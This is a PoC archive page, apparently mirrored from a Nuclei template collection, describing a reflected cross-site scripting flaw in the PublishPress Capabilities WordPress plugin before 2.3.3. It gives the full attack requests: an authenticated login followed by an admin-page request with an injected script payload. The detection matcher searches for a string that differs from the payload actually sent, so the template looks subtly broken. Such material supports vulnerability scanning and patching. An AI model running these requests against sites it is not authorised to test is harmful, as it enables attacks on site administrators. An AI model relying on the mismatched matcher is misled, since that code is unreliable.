---
title: 'wp-publishpress-capabilities-xss: PublishPress Capabilities < 2.3.3 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: publishpress
product: PublishPress Capabilities
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wp-publishpress-capabilities-xss.yaml
biupoc_url: https://poc.biu.life/ti/KF3H5oaPU2RXuQfXqDStm4pjY0p01X99bXKwjUIr70oV9ru0X6VGIhI7E59stL9v4moafpEJSZbiLwupoDw9BrmYa8okEW6yDLb4dHPFa0Ry4LuFszcGgsJkcus0LoXXVg
references:
- https://wpscan.com/vulnerability/88a57716-6e8b-4e98-884d-5534074c601a/
- https://pentest-tools.com/vulnerabilities-exploits/publishpress-capabilities-233-cross-site-scripting_27144
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/capability-manager-enhanced/publishpress-capabilities-232-reflected-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-publishpress-capabilities-user-role-access-editor-permissions-admin-menus-security-bypass-2-3/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.2
- https://solidwp.com/blog/wordpress-vulnerability-report-december-2021-part-3/
---

# wp-publishpress-capabilities-xss: PublishPress Capabilities < 2.3.3 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KF3H5oaPU2RXuQfXqDStm4pjY0p01X99bXKwjUIr70oV9ru0X6VGIhI7E59stL9v4moafpEJSZbiLwupoDw9BrmYa8okEW6yDLb4dHPFa0Ry4LuFszcGgsJkcus0LoXXVg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：PublishPress Capabilities
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The PublishPress Capabilities plugin for WordPress before 2.3.3 does not escape a form action URL before outputting it back in an attribute, leading to Reflected Cross-Site Scripting (XSS).

## PoC

```yaml
id: wp-publishpress-capabilities-xss

info:
  name: PublishPress Capabilities < 2.3.3 - Cross-Site Scripting
  author: ritikchaddha
  severity: medium
  description: |
    The PublishPress Capabilities plugin for WordPress before 2.3.3 does not escape a form action URL before outputting it back in an attribute, leading to Reflected Cross-Site Scripting (XSS).
  remediation: |
    Update the PublishPress Capabilities plugin to version 2.3.3 or later.
  reference:
    - https://wpscan.com/vulnerability/88a57716-6e8b-4e98-884d-5534074c601a/
  classification:
    cwe-id: CWE-79
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
  metadata:
    max-request: 2
    verified: true
    fofa-query: body="/wp-content/plugins/capability-manager-enhanced"
  tags: xss,wordpress,wp-plugin,wp,capability-manager-enhanced,authenticated,vuln

http:
  - raw:
      - |
        POST /wp-login.php?redirect_to=http%3A%2F%2F{{Hostname}}%2Fwp-admin%2Foptions-general.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In

      - |
        GET /wp-admin/admin.php?page=pp-capabilities-roles&a%22%3E%3Cscript%3Ealert("document.domain")%3C/script%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "<script>alert(document_domain)</script>"

      - type: word
        part: content_type
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009e804697e00b0636d8551bafe4794a712ae41fc667dfb1ed047a7f2afe809e13022100b8633fee2dbfdc9451bbf8237d08e86c762c6bdce821d25d1af843f713b0cd86:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-publishpress-capabilities-xss-publishpress-capabilities-2-3-3-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-publishpress-capabilities-xss-publishpress-capabilities-2-3-3-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wp-publishpress-capabilities-xss.yaml
- https://wpscan.com/vulnerability/88a57716-6e8b-4e98-884d-5534074c601a/
- https://pentest-tools.com/vulnerabilities-exploits/publishpress-capabilities-233-cross-site-scripting_27144
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/capability-manager-enhanced/publishpress-capabilities-232-reflected-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-publishpress-capabilities-user-role-access-editor-permissions-admin-menus-security-bypass-2-3/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.2
- https://solidwp.com/blog/wordpress-vulnerability-report-december-2021-part-3/
